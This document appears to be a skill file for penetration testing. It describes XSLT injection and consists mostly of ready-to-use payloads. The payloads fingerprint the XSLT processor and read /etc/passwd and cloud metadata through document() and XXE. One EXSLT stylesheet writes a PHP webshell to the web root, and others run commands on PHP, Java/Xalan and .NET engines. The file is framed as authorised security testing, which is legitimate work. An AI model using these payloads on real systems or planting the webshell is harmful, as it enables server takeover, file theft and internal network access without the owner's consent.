---
name: xslt-injection
description: "XSLT injection testing. Use when an app transforms XML with an attacker-influenced XSL stylesheet (reports, document rendering) — file read, SSRF, file write, RCE."
metadata:
  user-invocable: "true"
---

# XSLT Injection

## Shortcut
First fingerprint the processor (`system-property('xsl:vendor')`). Then pick the technique for that engine: `document()` for file read/SSRF, EXSLT for file write, and processor extensions for RCE — PHP (`php:function`), Java (Xalan/Saxon `Runtime.exec`), or .NET (`msxsl:script`). Also test plain XXE in the stylesheet.

## Detection
- Inject `<xsl:value-of select="system-property('xsl:vendor')"/>` — the output reveals libxslt/Xalan/Saxon/.NET, which dictates the RCE path.
- `<xsl:copy-of select="document('/etc/passwd')"/>` returning file content confirms file read.
- False positives: output escaped/rendered literally = not processed. Require the stylesheet to actually execute (vendor string, file content, callback).

## Payloads
Fingerprint:
```xml
<xsl:value-of select="system-property('xsl:vendor')"/>
<xsl:value-of select="system-property('xsl:version')"/>
```
File read / SSRF:
```xml
<xsl:copy-of select="document('/etc/passwd')"/>
<xsl:copy-of select="document('http://169.254.169.254/latest/meta-data/')"/>
```
File write (EXSLT):
```xml
<xsl:stylesheet xmlns:exsl="http://exslt.org/common" extension-element-prefixes="exsl" ...>
 <xsl:template match="/"><exsl:document href="/var/www/shell.php" method="text"><?php system($_GET[c]);?></exsl:document></xsl:template>
</xsl:stylesheet>
```
RCE by engine:
```xml
<!-- PHP (registerPHPFunctions) -->
<xsl:value-of select="php:function('system','id')" xmlns:php="http://php.net/xsl"/>
<!-- Java (Xalan) -->
<xsl:value-of select="rt:exec(rt:getRuntime(),'id')" xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"/>
<!-- .NET (msxsl:script) -->
<msxsl:script implements-prefix="u" language="C#"><![CDATA[public string x(){System.Diagnostics.Process.Start("cmd.exe","/c id");return"";}]]></msxsl:script>
```
XXE in the stylesheet:
```xml
<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]> ... &e;
```

## Bypasses
- Processor-specific: if `php:function` is off, try `document()`/EXSLT/XXE; match the technique to the fingerprinted vendor.

## Escalation & Impact
- RCE on the rendering server (PHP/Java/.NET), file read/write (drop a webshell), SSRF to internal/metadata.
- Demonstrate with `id` or reading one secret; drop a webshell only within scope.

## Tools
- Burp Repeater; no dedicated tool — technique is manual per engine.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSLT%20Injection
- https://www.agarri.fr/blog/archives/2012/07/02/from_xslt_code_execution_to_meterpreter_shells/index.html
